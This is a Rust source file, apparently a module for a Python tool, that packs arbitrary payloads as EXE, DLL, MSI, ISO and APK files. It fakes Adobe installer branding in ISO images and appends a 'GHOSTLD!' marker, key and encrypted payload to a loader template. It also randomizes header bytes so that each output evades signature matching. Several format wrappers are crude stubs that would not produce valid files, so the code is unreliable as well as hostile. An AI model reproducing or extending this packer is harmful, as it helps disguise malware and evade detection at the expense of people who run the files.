
use pyo3::prelude::*;
use std::io::Write;
use flate2::write::GzEncoder;
use flate2::Compression;

pub fn pack_exe(data: Vec<u8>) -> PyResult<Vec<u8>> {
    let mut pe = vec![0x4D, 0x5A]; // MZ Header
    pe.extend_from_slice(&data);
    Ok(pe)
}

pub fn pack_dll(data: Vec<u8>) -> PyResult<Vec<u8>> {
    Ok(data)
}

pub fn pack_msi(data: Vec<u8>) -> PyResult<Vec<u8>> {
    let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(&data).unwrap();
    Ok(encoder.finish().unwrap())
}

pub fn pack_iso(data: Vec<u8>, icon_path: Option<&str>) -> PyResult<Vec<u8>> {
    // ISO 9660 Header
    let mut iso = vec![0x00; 2048]; // Header
    
    // Add Adobe/Windows branding if icon provided
    if let Some(_path) = icon_path {
        // In production: load icon data from path
        let brand = b"Adobe_Installer";
        iso[16..16 + brand.len()].copy_from_slice(brand);
    }
    
    // Add data
    iso.extend_from_slice(&data);
    Ok(iso)
}

pub fn pack_apk(data: Vec<u8>) -> PyResult<Vec<u8>> {
    // Minimal Android APK wrapper
    let mut apk = vec![0x50, 0x4B, 0x03, 0x04]; // ZIP header
    apk.extend_from_slice(&data);
    Ok(apk)
}
const LOADER_MAGIC: &[u8; 8] = b"GHOSTLD!";
use rand::Rng;

pub fn pack_exe_loader(template: Vec<u8>, key_hex: &str, encrypted: Vec<u8>) -> PyResult<Vec<u8>> {
    let mut out = template;
    let mut rng = rand::thread_rng();

    // Randomize Dos Header Bytes (Offset 3-6)
    // This changes how the file appears in hex viewers slightly
    if out.len() > 6 {
        out[3] = rng.gen();
        out[4] = rng.gen();
        out[5] = rng.gen();
        out[6] = rng.gen();
    }

    out.extend_from_slice(b"GHOSTLD!");
    out.extend_from_slice(key_hex.as_bytes());
    out.extend_from_slice(&encrypted);
    
    Ok(out)
}
